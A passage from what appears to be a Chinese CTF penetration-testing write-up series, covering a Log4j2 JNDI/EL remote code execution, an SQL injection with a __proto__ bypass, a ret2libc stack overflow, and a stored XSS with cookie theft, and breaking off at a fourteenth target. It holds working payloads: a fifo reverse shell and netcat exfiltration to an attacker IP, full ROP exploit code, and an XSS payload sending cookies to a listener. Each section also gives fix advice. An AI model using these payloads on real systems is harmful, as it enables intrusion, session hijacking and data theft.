注意 `ResourceRef` 的 5 参构造默认工厂是 `org.apache.naming.factory.ResourceFactory`，**必须用 7 参构造显式传 `org.apache.naming.factory.BeanFactory`**，否则 `getFactoryClassName()` 根本不是 BeanFactory。

LDAP 的 SearchResultEntry 只回一个二进制属性：

```python
attrs = [
    ("javaSerializedData", [open("ref.ser", "rb").read()]),
    ("javaClassName", ["javax.el.ELProcessor"]),
]
```

本地先验证整条链：JDK 8 起一个 `InitialContext().lookup("ldap://127.0.0.1:1389/o")` 客户端，classpath 放 tomcat-embed-core + tomcat-embed-el 9.0.8，EL 用 `exec("sleep 3").waitFor()`：

```
lookup => javax.el.ELProcessor@2aa3cd93 elapsed=3391
```

3.4 秒，链路成立。把同一份 `ref.ser` 换到靶机，再打一次：

```bash
time curl -sS --interface 10.0.0.180 \
  'http://26.112.1.65:8080/track?no=%24%7Bjndi%3Aldap%3A%2F%2F10.0.0.180%3A1389%2Fo%7D'
```

```
{"success":false,"traces":[],"message":"暂无该运单的物流信息"}
[200] 5.046290s
```

HTTP 请求被 EL 里的 `sleep 5` 拖住了 5 秒——**命令执行确认，权限是 root**。

### 7. 容器里没有 bash

接下来是回连。先探测解释器，仍然用同步延时做判定：

```
exec("bash -c sleep${IFS}3").waitFor()   -> 0.05s
exec("sh -c sleep${IFS}3").waitFor()     -> 3.05s
```

靶机是 Alpine 类镜像，只有 `sh`，没有 `bash`。这里有个细节：`$IFS` 后面直接跟数字会被当成变量名（`$IFS3` → 变量 `IFS3`，空），必须写 `${IFS}` 或让 `$IFS` 后面跟非标识符字符。

### 8. 回显：一次性命令 + nc

先试反向 shell：

- `nc -e /bin/sh 10.0.0.180 4444`：没有回连，busybox 的 nc 不一定带 `-e`。
- fifo 版本 `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ... >/tmp/f`：连上了，但会话立刻断开。

最后放弃交互 shell，改用一次性回传，把命令输出直接管道给 nc：

```
sh -c (id;ls -la /;cat /flag.txt) | nc 10.0.0.180 4445
```

用 `${IFS}` 拼空格后由 EL 的 `Runtime.exec` 执行。回传结果：

```
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),...
...
-rw-r--r--    1 root     root            42 Nov 26 09:33 flag.txt
...
flag{9bfbc233-caa3-3152-eacd-fbdb****}
```

### 9. 读 flag

`/flag.txt` 就是目标文件，内容已经回传：

```
flag{9bfbc233-caa3-3152-eacd-fbdb****}
```

### 收尾：这题考什么

一句话：**业务响应恒定不代表没有 sink，日志本身就是 sink。**

- Log4j2 的 `${jndi:...}` 在写日志时同步求值。先用一次 LDAP 回连确认，再谈利用；不要因为接口“没有回显”就放弃。
- Tomcat 的 `BeanFactory` 只吃 `ResourceRef`。LDAP 里回普通 `javaNamingReference` 会被 `instanceof` 拦掉，正确姿势是 `javaSerializedData` + 本地序列化的 `ResourceRef`；7 参构造里工厂要显式写成 `BeanFactory`。
- EL 版本差异要先本地打样：静态方法、`new` 未必可用，反射 `getMethod(...).invoke(null)` 最稳；用 `exec(...).waitFor()` 做同步 oracle，`exec` 本身是异步的，看响应时间会误判。
- 极简容器没有 bash，`sh` + `${IFS}` + `命令 | nc` 的一次性回传比交互 shell 可靠。

修复建议：Log4j2 升到 2.17.1 以上（或移除 `JndiLookup`、设置 `log4j2.formatMsgNoLookups=true`）；不要把用户输入原样写进日志；应用以非 root 运行；JDK 保持 `com.sun.jndi.ldap.object.trustSerialData=false`，并限制应用容器的出站连接。

### 附录 J：踩过的坑

**坑 0 · LDAP 回连不等于命令执行。**
第一次看到目标连上 1389 就以为成了，实际上普通 `Reference` 被 `BeanFactory` 的 `instanceof ResourceRef` 直接拒绝。必须用 `javaSerializedData` 回 `org.apache.naming.ResourceRef`。

**坑 1 · `ResourceRef` 的默认工厂不是 BeanFactory。**
`new ResourceRef(cls, null, null, null, true)` 的 `getFactoryClassName()` 是 `org.apache.naming.factory.ResourceFactory`。要显式用 7 参构造传 `BeanFactory`，序列化前打印一次 `getFactoryClassName()` 自检。

**坑 2 · EL 不支持静态方法和 `new`。**
`"".getClass().forName("java.lang.Runtime").getRuntime()` 报 `MethodNotFoundException`，`new java.util.Date()` 解析失败。改用 `getMethod("getRuntime").invoke(null)`。

**坑 3 · `$IFS` 后面跟数字会被吞。**
`sleep$IFS3` 被解析成变量 `IFS3`（空），脚本变成 `sleep`。写 `${IFS}`。

**坑 4 · `exec` 是异步的。**
只看 `exec(...)` 的返回时间判断不了命令是否执行。加 `.waitFor()`，或让命令本身回连。

**坑 5 · 没有 bash，fifo 交互 shell 会秒断。**
`nc -e` 在 busybox 上不一定可用；fifo 版本虽然能连上，但 `sh -i` 在非 TTY 下很快退出。一次性 `(cmd) | nc` 最稳。

**坑 6 · 实例没启动时的端口结论是假的。**
未启动时扫 `26.112.1.0/24` 会看到“全员 up、只有 21 开放”，那是网关代答。先确认实例 `STARTED`，再扫。

---

## 第十一台：网上商城系统（26.112.1.75:3000）

> **题目**：某政府单位的「网上商城系统」（http://26.112.1.75:3000）上线试运行，站点提供源码包下载（`/www.zip`）。请对该系统进行渗透测试，以 VIP 会员身份登录并提交系统 flag。

### 1. 到达靶机：Wi-Fi 的默认路由把包劫走了

前四台的姿势是 `curl --interface 10.0.0.180`，这台连绑定源地址都还是超时。原因不在靶机：本机同时挂着 Wi-Fi 热点，默认路由在 WLAN 上，`26.112.1.75` 的目的地查找直接选了 WLAN 出口——Windows 的路由是**按目的地**选接口的，源地址绑定不改变选路。看一下就明白了：

```powershell
Find-NetRoute -RemoteIPAddress 26.112.1.75 | ft InterfaceAlias,NextHop,DestinationPrefix
```

```
InterfaceAlias NextHop     DestinationPrefix
-------------- -------     -----------------
WLAN           172.20.10.1 0.0.0.0/0
```

实验网卡 `以太网` 的接口度量被设成了 9000（WLAN 是 45），默认路由永远轮不到它。补一条主机路由，把这一台的目标交给实验室网关 `10.0.0.1`：

```bat
route add 26.112.1.0 mask 255.255.255.0 10.0.0.1 if 4
```

```
操作完成!
```

```powershell
Find-NetRoute -RemoteIPAddress 26.112.1.75 | ft InterfaceAlias,NextHop,DestinationPrefix
```

```
InterfaceAlias NextHop     DestinationPrefix
-------------- -------     -----------------
以太网         10.0.0.1    26.112.1.75/32
```

```bash
curl -s -o /dev/null -w "http=%{http_code}\n" http://26.112.1.75:3000/
```

```
http=200
```

> 结论：HTB 那套“绑源地址”的经验在这里不够用。先 `Find-NetRoute` 看真实出口，再决定是绑源还是补路由。收工后 `route delete 26.112.1.75` 撤掉。

### 2. 源码先到手：三个文件，两处可注

题目把源码包放在了站点根目录，`/www.zip` 一顿就是全部家当：

```bash
curl -s -o www.zip http://26.112.1.75:3000/www.zip -w "http=%{http_code} size=%{size_download}\n"
```

```
http=200 size=3539
```

```bash
unzip -o www.zip -d src && find src -type f
```

```
src/app.js
src/package.json
src/public/index.html
```

依赖就两个：`express@4.18.2` 和 `better-sqlite3@9.3.0`。`app.js` 一共五十来行，启动时重建库、灌十万条随机账号，再随机挑一个当 VIP：

```javascript
const db = require('better-sqlite3')('mall.sqlite3');
db.exec(`CREATE TABLE customer_accounts(account_no INTEGER PRIMARY KEY, login_name TEXT, passwd TEXT);`);

let flagCache = null;
function getFlag() { ... fs.readFileSync('/flag.txt', 'utf8').trim() ... }

const customers = [...Array(100_000)].map(() => ({
    login_name: `cust-${crypto.randomUUID()}`,
    passwd: crypto.randomBytes(8).toString("hex")
}));

const isVip = {};
const vipCustomer = customers[Math.floor(Math.random() * customers.length)];
isVip[vipCustomer.login_name] = true;
```

登录接口把两个字段原样插进模板字符串，这是第一处；判定链是“SQL 命中一行 **且** `isVip[account]` 为真”，这是第二处：

```javascript
const query = `SELECT account_no FROM customer_accounts WHERE login_name = '${account}' AND passwd = '${passwd}';`;
const no = db.prepare(query).get()?.account_no;
if (!no) return res.redirect("/?msg=" + encodeURIComponent("账号或口令错误，请重新输入"));

if (customers[no] && isVip[account]) return res.redirect("/?grant=" + encodeURIComponent(getFlag()));
return res.redirect("/?msg=" + encodeURIComponent("本服务目前仅向VIP会员开放，普通账号暂无访问权限"));
```

十万条 UUID 账号，爆破 VIP 名等于大海捞针。但这两处漏洞都不需要知道 VIP 是谁：SQL 注入负责“返回一行”，原型链负责“让 `isVip[account]` 为真”。

### 3. 第一次打空：`!0` 把成功当成了失败

先按常规思路打 `passwd`：`' OR 1=1 --` 后面的条件全部短路，`.get()` 必然拿到第一行：

```bash
curl -s -i -X POST http://26.112.1.75:3000/mall/auth \
  --data-urlencode "account=x" \
  --data-urlencode "passwd=' OR 1=1 --"
```

```
HTTP/1.1 302 Found
Location: /?msg=%E8%B4%A6%E5%8F%B7%E6%88%96%E5%8F%A3%E4%BB%A4%E9%94%99%E8%AF%AF...
```

解码后是“账号或口令错误”。注入明明生效，为什么还报登录失败？看 `account_no` 的定义：`INTEGER PRIMARY KEY` 从 **0** 开始，而判断写的是 `if (!no)`——`!0 === true`，第 0 行被当成“没查到”。这不是注入失败，是成功之后的假阴性。

把命中行推到 1 号：

```bash
--data-urlencode "passwd=' OR account_no=1 --"
```

拼出来是 `WHERE login_name = 'x' AND passwd = '' OR account_no=1 --';`，`AND` 优先级高于 `OR`，最后等价于“任意行里 account_no=1 的那一行”。

### 4. 第二处：用 `__proto__` 顶掉 VIP 判定

SQL 通了，还差 `isVip[account]`。`isVip` 是普通对象字面量，原型链上的属性照样能被方括号取到——`isVip["__proto__"]` 返回 `Object.prototype`，是真值：

```javascript
> const isVip = {};
> Boolean(isVip['__proto__'])
true
> Boolean(isVip['toString'])
true
```

所以 `account` 传 `__proto__`（`constructor`、`toString` 同理），`passwd` 负责注入。两个条件同时满足：

```bash
curl -s -i -X POST http://26.112.1.75:3000/mall/auth \
  --data-urlencode "account=__proto__" \
  --data-urlencode "passwd=' OR account_no=1 --"
```

```
HTTP/1.1 302 Found
Location: /?grant=flag{2a8423c0-a4a6-cd12-8b72-e5067e88****}
```

一次成，重放结果一致。

### 5. 读 flag

`grant` 参数就是 `/flag.txt` 的内容，flag 已回传：

```
flag{2a8423c0-a4a6-cd12-8b72-e5067e88****}
```

### 收尾：这题考什么

一句话：**给了源码就先读源码，两个判定条件要分别打穿。**

- 登录成功需要两件事同时成立：SQL 查得到行、`isVip` 认这个账号。只注 SQL 只能拿到“仅向 VIP 开放”，只猜 VIP 名则永远猜不到——分而治之才是最短路径。
- `if (!no)` 这类写法会把合法的 `0` 当失败。看到“注入没反应”时先怀疑判定逻辑，而不是先怀疑注入语法；把条件收窄到非 0 行就能分辨。
- JS 里 `obj[userInput]` 天生不安全：`__proto__` / `constructor` / `toString` 都是真值，任何“查到就放行”的白名单式判断都会被原型链顶穿。
- 源码包直接放在站点根目录本身也是泄露——这台机器的第一步就只是 `curl /www.zip`。

修复建议：SQL 一律走预编译参数（`db.prepare('... WHERE login_name = ? AND passwd = ?').get(account, passwd)`）；查询结果判空用 `no === undefined` 而不是 `!no`；会员表改 `Map` 或 `Object.create(null)`，取键用 `Object.hasOwn(isVip, account)`；源码包不要放在 web 根目录。

### 附录 K：踩过的坑

**坑 0 · 绑了源地址还是超时。**
`curl --interface 10.0.0.180` 在前十台都好使，这台不行：Wi-Fi 的默认路由度量更优，包从 WLAN 出去了。先 `Find-NetRoute -RemoteIPAddress <目标>` 看出口，必要时 `route add <目标>/32 10.0.0.1 if <实验网卡索引>`。注意这条路由需要管理员权限，`New-NetRoute` 在普通权限下直接 `拒绝访问`。

**坑 1 · 注入“没反应”其实是命中 0 号行。**
`' OR 1=1 --` 返回的是 `account_no=0`，被 `if (!no)` 吃掉，页面报“账号或口令错误”。判定成功的标准不是“页面跳转”，而是“SQL 是否返回了行”——用 `OR account_no=1` 这种可控行号验证。

**坑 2 · `account` 里做注入会同时把 `isVip` 的键写坏。**
`isVip[account]` 用的是原始输入字符串。在 `account` 字段里注入，键就变成 `x' OR 1=1 --`，永远不在会员表里；注入必须落在 `passwd`，`account` 只留 `__proto__` 这一个干净的真值键。

**坑 3 · `better-sqlite3` 只允许单语句。**
`prepare()` 会拒绝分号拼接的第二条语句，堆叠注入在这里行不通。注释用 `--` 就够，`--';` 的尾巴会被当注释吃掉。

---

## 第十二台：NC-9090 网络设备管理后台（26.112.1.71:8080）

> **题目**：对该团伙研发组所使用的资产进行分析后发现，其使用的某网络设备管理后台被映射到了公网（http://26.112.1.71:8080）。该资产的服务端程序已在前期工作中取出（附件：`server.zip`、`libc-2.27.zip`），团伙成员可通过浏览器访问该系统，请找到程序漏洞并获取服务器权限。

前十一台都是 Web / 固件题，第十二台换成了二进制：命题方给了一份 22 KB 的 `server` 和配套的 `libc-2.27.so`，线上是一个自研的 HTTP 管理后台，唯一能写的入口是配置上传 `POST /api/upload`。漏洞不在 Web 层——JSON 和 base64 都解析得很规矩——而在最后一个 `memcpy`：长度字段来自上传的配置，校验只看“不超过解码后的长度”，没人看 256 字节的栈目标。没有 canary、没有 PIE，先泄露 `puts` 再 ret2libc，最后以 root 读出 `/app/flag`。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.71:8080`（NC-9090 网络设备管理后台） |
| 系统 | Linux 容器，非 PIE ELF，目标 libc `libc-2.27.so` |
| 初始凭据 | 无，后台匿名可达 |
| 入口 | `POST /api/upload` 配置导入 |
| 关键点 | 三层 base64/JSON 解析、`real_size` 无校验进 `memcpy`、`puts@got` 泄露、ret2libc |

### 1. 到达与侦察：只有一个上传接口

访问姿势与前几台一致，必须绑实验网卡源地址，否则直接超时：

```bash
curl -sS -i --interface 10.0.0.180 http://26.112.1.71:8080/
```

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Connection: close

<title>NC-9090 智能网络设备管理后台</title>
...
<code>v2.3.1</code>
```

页面把功能列得很清楚：`POST /api/upload` 接收 JSON 配置，`/template` 给模板。模板接口直接交代了协议字段：

```bash
curl -sS --interface 10.0.0.180 http://26.112.1.71:8080/template.json
```

```json
{
  "protocol": "NC9090-CFG/2.0",
  "device": { "model": "NC-9090", "sn": "NC9090-2026-00012345" },
  "wireless": { "ssid": "NetCraft-5G", "passphrase": "NetCraft@2026", "channel": 6 },
  "access": { "admin_user": "admin", "admin_pwd": "admin@NC9090", "telnet_port": 23 },
  "packet": { "max_size": 64, "real_size": 13, "data": "SGVsbG8gTkMtOTA4MA==" }
}
```

附件两份：`server`（22920 字节）与 `libc-2.27.so`。先确认类型和保护：

```bash
file server
```

```
server: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0,
BuildID[sha1]=70e57aa51c7facf1e754073a9a6afa63d58bbb26, stripped
```

```
RELRO    Partial RELRO
Stack    No canary found
NX       NX enabled
PIE      No PIE (0x400000)
```

给了 libc 本身就是信号：目标是固定的 libc-2.27，利用按 ret2libc 设计；stripped 但非 PIE，地址固定，静态逆足够。注意线上品牌是 NC-9090 / CFG 2.0，附件里却是 NC-9080 / CFG 1.x——同一套代码的不同品牌构建，字符串等长，`.text` 与 `.got` 布局不变，后面用泄露值验证。

### 2. 逆向：从 `/api/upload` 到 `0x400fa0`

`strings` 里的业务串把协议交代完了：`NC9080-CFG/1.0`、`protocol`、`real_size`、`max_size`、`packet mirror xsum`、`/api/upload`、一堆中文错误文案。请求解析在 `0x401d0d`：

```
sscanf(buf, "%7s %255s %15s")     ; 方法 / 路径 / 版本
strstr(buf, "\r\n\r\n")           ; body 起点
路径分发: "/" / "/template" / "/api/upload"
```

上传流程分五步：

1. 从 body 里取 `"file"`，base64 解码成配置 JSON；
2. `0x401cc2` 解析配置并打印（protocol / device / wireless / access / packet），不做任何校验；
3. 取 `packet.real_size`、`packet.max_size`、`packet.data`；
4. 对 `packet.data` 做 base64 解码，校验 `decoded_len >= real_size`；
5. 调用 `0x400fa0(buf, max_size, real_size)`。

洞在第五步。`0x400fa0` 还原出来是：

```c
void mirror(char *src, int max_size, int real_size) {
    char dst[0x100];
    if (max_size > 0x100) max_size = 0x100;   // 写进局部变量，之后从未使用
    printf("[+] 收到 %u 字节配置数据，已写入缓冲区。\n", real_size);
    memcpy(dst, src, real_size);              // 真正的拷贝长度
    puts("[+] 配置数据处理完成。");
}
```

栈布局：`dst = rbp-0x100`，saved rbp 在 `+0x100`，返回地址在 `+0x108`。唯一的上界校验是“不超过 base64 解码后的长度”，与 256 字节的目标缓冲区毫无关系；`real_size` 只要不大于解码长度就能任意大。没有 canary，覆盖返回地址即得控制流。

### 3. 两阶段利用：泄露 `puts`，再 `system("/bin/sh")`

利用分两次请求，第一次泄露、第二次执行；中间靠 `0x40219f` 的请求循环复用同一条连接。

二进制地址（附件版本）：

| 项 | 地址 |
| --- | --- |
| `pop rdi; ret` | `0x400f9b` |
| `ret` | `0x400c56` |
| `puts@plt` | `0x400c90` |
| `puts@got` | `0x605028` |
| 请求循环 | `0x40219f` |

stage 1 的链（`0x138` 字节，正好是 3 的倍数）：

| 偏移 | 内容 |
| --- | --- |
| `0x000` | `'A' * 0x100` |
| `0x100` | saved rbp（任意值） |
| `0x108` | `pop rdi; ret` |
| `0x110` | `puts@got` |
| `0x118` | `ret`（调 `puts` 前对齐） |
| `0x120` | `puts@plt` |
| `0x128` | `ret`（回循环前对齐） |
| `0x130` | `0x40219f` |

第二个 `ret` 是必须的。`0x40219f` 正常是被 `call` 进来的，入口 `rsp % 16 == 8`；ROP `ret` 进去时 `rsp % 16 == 0`，循环里的 `sscanf` / `printf` 会踩 `movaps`，现象是连接直接 EOF、没有任何输出。

还有一个解析细节：`stdout` 已经被 `dup2` 到 socket，`0x400fa0` 在 `memcpy` 之后还会打印两行中文调试信息，泄露值紧跟其后。所以不能 `recvline`，要锚定 `[+] 配置数据处理完成。\n` 之后取 6 字节：

```
[+] 收到 312 字节配置数据，已写入缓冲区。
[+] 配置数据处理完成。
puts@libc = 0x770d29309970        # 低 12 位 0x970
```

`0x970` 与 `libc-2.27.so` 的 `puts` 偏移 `0x80970` 吻合，说明线上 libc 与附件一致、二进制布局也没漂。用它算 base：

```
puts      0x80970
system    0x4f420
/bin/sh   0x1b3d88
```

stage 2 只需要 `pop rdi; binsh; ret; system`。payload 长度补 `'A'` 到 3 的倍数——`0x4013fb` 的 base64 解码器遇到 `=` 会直接 break，带 padding 会让实际解码长度变短，`real_size` 校验和拷贝都跟着出错：

```python
POP_RDI, RET = 0x400f9b, 0x400c56
PUTS_PLT, PUTS_GOT, LOOP = 0x400c90, 0x605028, 0x40219f

def stage1():
    p  = b'A' * 0x100 + p64(0xdeadbeef)
    p += p64(POP_RDI) + p64(PUTS_GOT) + p64(RET) + p64(PUTS_PLT)
    p += p64(RET) + p64(LOOP)          # 第二个 RET 负责对齐
    return p

def stage2(base):
    p  = b'A' * 0x100 + p64(0xdeadbeef)
    p += p64(POP_RDI) + p64(base + 0x1b3d88) + p64(RET) + p64(base + 0x4f420)
    return p + b'A' * ((-len(p)) % 3)  # 避免 base64 '='
```

外层照模板套两层 base64：`{"file": base64(配置)}`，配置里 `packet.real_size = len(payload)`、`packet.data = base64(payload)`。脚本用原生 socket、绑定 `10.0.0.180`，在 Windows Python 里跑（WSL 的 NAT 会把源地址改写掉）：

```python
s = socket.socket()
s.bind(('10.0.0.180', 0))
s.connect(('26.112.1.71', 8080))
```

stage 2 之后 `system("/bin/sh")` 的 stdin/stdout 就是这条连接：

```
PWNED
uid=0(root) gid=0(root) groups=0(root)
/app
```

`/app/flag` 是 42 字节、`root:root 644`，root 直接读：

```
flag{a7be63fb-e93a-3fe0-4c2f-2b1a420e****}
```

### 收尾：这题考什么

一句话：**HTTP 只是外壳，真正的入口是“长度字段 → memcpy”；校验只保证读不越界，没保证写不越界。**

- 给了 libc + stripped 非 PIE：先看保护，再找“长度可控的 `memcpy`/`strcpy`”，偏移直接算；不要一上来就堆题。
- 校验条件要读全：`decoded_len >= real_size` 只约束源缓冲区，目标缓冲区是 256 字节的栈数组，两者之间没有任何关系；clamp 写错变量等于没有校验。
- 有请求循环就分阶段打：第一次泄露、第二次执行，比在一条链里同时 leak + exec 简单，代价是要处理 16 字节对齐。
- 泄露解析要把调试输出当协议的一部分：stdout 在 socket 上、泄露前有中文文案，锚点比按行读稳。

修复建议：`memcpy` 长度取 `min(real_size, sizeof(dst))` 并对 `real_size` 设上限；clamp 的结果必须用于真正的拷贝参数；开启 canary / PIE / Full RELRO；服务端以非 root 运行，flag 收紧权限。

### 附录 L：踩过的坑

**坑 0 · 不绑源地址直接超时。**
和前几台一样，默认路由走 Wi-Fi，`curl` 只会等到超时。`--interface 10.0.0.180` 直接通；利用脚本要显式 `bind` 源地址。WSL 里绑定宿主机网卡地址不可行（NAT 会改写），所以脚本放在 Windows Python 跑。

**坑 1 · 线上是 NC-9090 / CFG 2.0，附件是 NC-9080 / CFG 1.x。**
先用一次 benign 上传确认服务端接受协议字段，再用泄露值的低 12 位验证 libc。这里两版字符串等长，`.text` / `.got` 地址不变；如果品牌字符串长度不同，`.rodata` 之后的 `.got` 会整体漂移，附件里的 `puts@got` 就不能直接用。

**坑 2 · 回到请求循环没对齐，连接直接 EOF。**
第一次跑 stage 1 时链尾只放了 `0x40219f`，`puts` 泄露完就断开，没有任何后续输出。原因是 `rsp % 16` 差 8，循环里的 `sscanf` 踩了 `movaps`。链尾补一个 `ret` 后恢复正常。

**坑 3 · base64 的 `=` 会让解码提前结束。**
`0x4013fb` 把 `0x3d` 当终止符。payload 带 padding 时 `decoded_len` 比预期少，`real_size` 校验过不去（或拷贝长度不足）。把 payload 补 `'A'` 到 3 的倍数。

**坑 4 · 泄露前有中文调试行。**
`[+] 收到 N 字节配置数据...` 和 `[+] 配置数据处理完成。` 都在泄露值之前，`recvline` 拿到的是文案。锚定固定文案再取 6 字节。

**坑 5 · `max_size` 不参与拷贝。**
它在 `0x400fa0` 里被 clamp 到一个再也没用过的局部变量，真正决定 `memcpy` 长度的是 `real_size`。别把模板里的 `max_size: 64` 当成溢出上界。

---

## 第十三台：合作伙伴门户（26.112.1.74）

> **题目**：某车企的合作伙伴门户（http://26.112.1.74）疑似被外部人员越权访问，请对该站点进行渗透测试，获取管理员权限并提交系统 flag。

这台的剧情是"合作方门户被外部人员越权访问"。前台是一套很干净的 ESG 官网，真正的业务全压在 `/api/` 下：一个只写在页面里的合作方邮箱、一个四位数的找回密码验证码、一段后台会原样渲染的报表描述——三段拼起来，就是从"合作伙伴"走到"系统管理员"。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.74` |
| 系统 | Apache 2.4.65 (Debian) + PHP 8.1.34 |
| 初始凭据 | 无 |
| 入口 | `/api/forgot-password.php`，4 位验证码无频控 |
| 关键点 | 合作方账号接管 → 报表描述存储型 XSS → 管理员会话劫持 |

### 1. 到达：绑源地址、只剩 80、一份 `robots.txt`

和前面几台一样，默认路由走 Wi-Fi，直接 `curl` 只会超时；把源地址绑到实验网卡就通：

```bash
curl -sS --interface 10.0.0.180 -i http://26.112.1.74/
```

```
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Debian)
Content-Type: text/html
```

全端口扫描也改成绑定源地址的 socket 来做，结果只有 `80/tcp`。首页是纯静态站，导航里只有 `login.html` 和 `reports-manage.html` 两个带交互的页面，二者的 XHR 全指向 `./api/`，说明后端在这一层。

`robots.txt` 直接把后台目录写出来了：

```bash
curl -s --interface 10.0.0.180 http://26.112.1.74/robots.txt
```

```
User-agent: *
Disallow: /hemukeji/
```

`/hemukeji/` 本身 403，但里面文件是好的：`/hemukeji/panel.php` 302 到 `manager_backend_login.php`，也就是"用户名 + 密码 + 4 位图形验证码"的系统管理登录页。后台这条路先记下，正面突破留到后面判断。

### 2. 用户枚举：`send` 的两套回包

门户的找回密码分两步，`send` 负责发码、`verify` 负责校验并改密。`send` 对"用户是否存在"给了两套完全不同的文案：

```bash
curl -s --interface 10.0.0.180 -X POST \
  -H 'Content-Type: application/json' \
  -d '{"action":"send","email":"contact@hes-tech.com"}' \
  http://26.112.1.74/api/forgot-password.php
```

```json
{"success":false,"message":"未找到该用户"}
```

用户存在时返回的是 `{"success":true,"message":"密码重置验证码已发送到您的邮箱"}`。这就是一个干净的布尔 oracle，连频率限制都没有。

`partners.html` 是合作方墙，每个卡片的悬浮层里都带一个邮箱，一共 118 个。逐个打 `send`，只有一个是活账号：

```
global-partnerships@byd.com
```

顺手把公司域名下的 `admin@`、`manager@`、`it@` 等常见前缀也试了一遍，全是"未找到该用户"——`users` 表里就只有这一个合作方账号，这是题目故意留的入口。

### 3. 四位验证码：从 0000 到 9999 只要三秒

`verify` 的回包同样分得很细：码错是"验证码错误"，邮箱没发过码是"验证码已过期或不存在"，说明验证码是**按邮箱落库**的，和会话无关。整个流程看不到任何尝试次数上限，也没有锁定或退避：

```bash
# 0000-9999 并发试，命中即停
python brute_code.py
```

```
HIT 1729 {"success":true,"message":"密码重置成功"}
```

四十个线程三秒就跑完了。重置后直接登录：

```json
{"success":true,"message":"登录成功","email":"global-partnerships@byd.com"}
```

### 4. 合作伙伴区：报表接口的真实形状

登录后拿到的是"报表管理"，接口只有 `reports.php` 一个。先把它的动作面摸清——拿 8320 个常见动作名去打，只有四个不是"未知操作"：

```
list / upload / detail / delete
```

`list` 只返回当前账号的报表，一开始是空的；`detail` 走 `intval(id)`，`id=1 OR 1=1` 会被截成 1，不是注入；`delete` 不区分属主，但表里也只有自己的数据。水平越权这条路是空的。

上传卡得很死：只收 `.pdf`，MIME、扩展名、文件头三道校验，`a.pdf.php`、`a.php.pdf`、`.PDF` 全被拒。落盘名是 `<userhash>_<ts>_<原名>`，返回的 `url` 是 `./uploads/reports/...`，但按这个路径直接请求是 404——文件落在 webroot 之外，就算传上去也没有执行面。

真正的缺陷在 `description`。前端渲染表格时直接 `'<td>' + desc + '</td>'` 拼 HTML，后台审批页同样把这段描述原样插进 DOM。上传时不做任何转义，这里就是存储型 XSS。

### 5. 存储型 XSS：管理员浏览器自己把 Cookie 交出来

先起一个回连监听（`0.0.0.0:8080`，日志里连同请求头一起记），再上传一份正常 PDF，把 payload 写进描述：

```html
<img src=x onerror="new Image().src='http://10.0.0.180:8080/p2?c='+encodeURIComponent(document.cookie)">
```

一分钟左右，回连日志里出现了管理员的浏览器：

```
GET /p2?c=PHPSESSID%3Dfb4c5947b3f76a3a476b1c131fd0056f
UA=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 ... Chrome/120.0.0.0 Safari/537.36
```

拿到 `PHPSESSID` 后直接换成管理员的会话：

```bash
curl -s --interface 10.0.0.180 \
  -H 'Cookie: PHPSESSID=fb4c5947b3f76a3a476b1c131fd0056f' \
  http://26.112.1.74/hemukeji/panel.php
```

```
HTTP/1.1 200 OK
Title: 系统管理面板
管理员: hemu
```

### 6. flag：`hemu` 的系统信息

面板没有别的门，`panel.php` 的"系统信息"卡片直接把 flag 打在页面上：

```
flag{146a4879-b0d3-96a7-8a91-****}
```

同一页的"报表审批管理"会列出所有合作方提交的报表并提供通过/驳回按钮——也就是说，任何合作方都能往管理员的浏览器里塞一段 HTML，这是整条链真正值钱的地方。

### 收尾：这题考什么

一句话：**入口不在登录框，在"找回密码"；提权不在接口，在"后台会渲染你的输入"。**

- 用户枚举是最便宜的一步：只要两套文案不一致，就先做字典，再谈爆破。合作方名单本身就挂在官网上，等于把用户名列表送给你。
- 四位验证码 + 无频控 = 秒破。这类流程要看的不是码长，而是"有没有次数上限、有没有和会话/邮箱绑定、错误回包里能不能区分状态"。
- 图形验证码是防爆破的，不是拿来破的：错误文案合并、每次刷新、无 timing 差异，OCR 识别率撑不到能跑字典的程度——这时候应该去找业务层的信任问题，而不是继续调 OCR。
- 存储型 XSS 的价值取决于"谁会看"：后台审批列表原样渲染合作方输入，等于把管理员的会话交给了每一个合作方。

修复建议：找回密码统一回包、验证码改 6 位且加次数与时间窗、重置令牌一次性且绑定会话；报表描述在服务端转义（或前端用 `textContent`）、对富文本做白名单清洗，后台加 CSP；管理会话加 `HttpOnly` + `SameSite`，并对审批操作做二次确认。

### 附录 M：踩过的坑

**坑 0 · 后台验证码不是用来破的。**
`manager_backend_login.php` 的验证码 4 个字符、每次请求都刷新，而且把"用户名错/密码错/验证码错"合并成同一句话。我拿 `ddddocr` 做了旋转投票，识别率也就七成左右，又试了用响应耗时区分"验证码是否通过"——TCP 抖动比业务耗时还大，没有 oracle。最后用 6 线程 × 4 次重试跑了 5000 条弱口令，全灭。结论：验证码这条路是死路，及时掉头。

**坑 1 · 上传成功 ≠ 文件可访问。**
`url` 字段给了 `./uploads/reports/<hash>_<ts>_<name>`，但换成 `/uploads/reports/...`、`/api/uploads/reports/...` 都是 404。文件落在 webroot 之外，这个 404 不是上传失败，而是"根本没有这个 HTTP 入口"。

**坑 2 · `<script>` 不触发，`onerror` 触发。**
同一批里传了 `<script src=...>`、`<svg onload=...>`、`<img src=x onerror=...>` 三条，只有 `img onerror` 打回了请求——后台对 `script` 标签做了处理，但没处理事件属性。存储型 XSS 的测试要多准备几种标签，别一条不响就放弃。

**坑 3 · 跨域的 `<img>` 不会带目标站 Cookie。**
第一次回连的日志里 `Cookie` 头是 `None`，很容易误判成"机器人没登录"。实际上图片请求发往 `10.0.0.180`，浏览器只会带 `10.0.0.180` 的 Cookie；要拿目标站的会话，必须让 JS 去读 `document.cookie` 再拼进 URL 外带。

---

## 第十四台：云枢网盘（26.112.1.73:8080）

> **题目**：请对云枢网盘系统（http://26.112.1.73:8080，入口 `/login.html`）进行代码审计并获取 flag。任务：获取服务器权限，找到并提交 flag 文件内容。（源码包可通过站点 `/www.zip` 下载）

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.73:8080`（云枢网盘） |
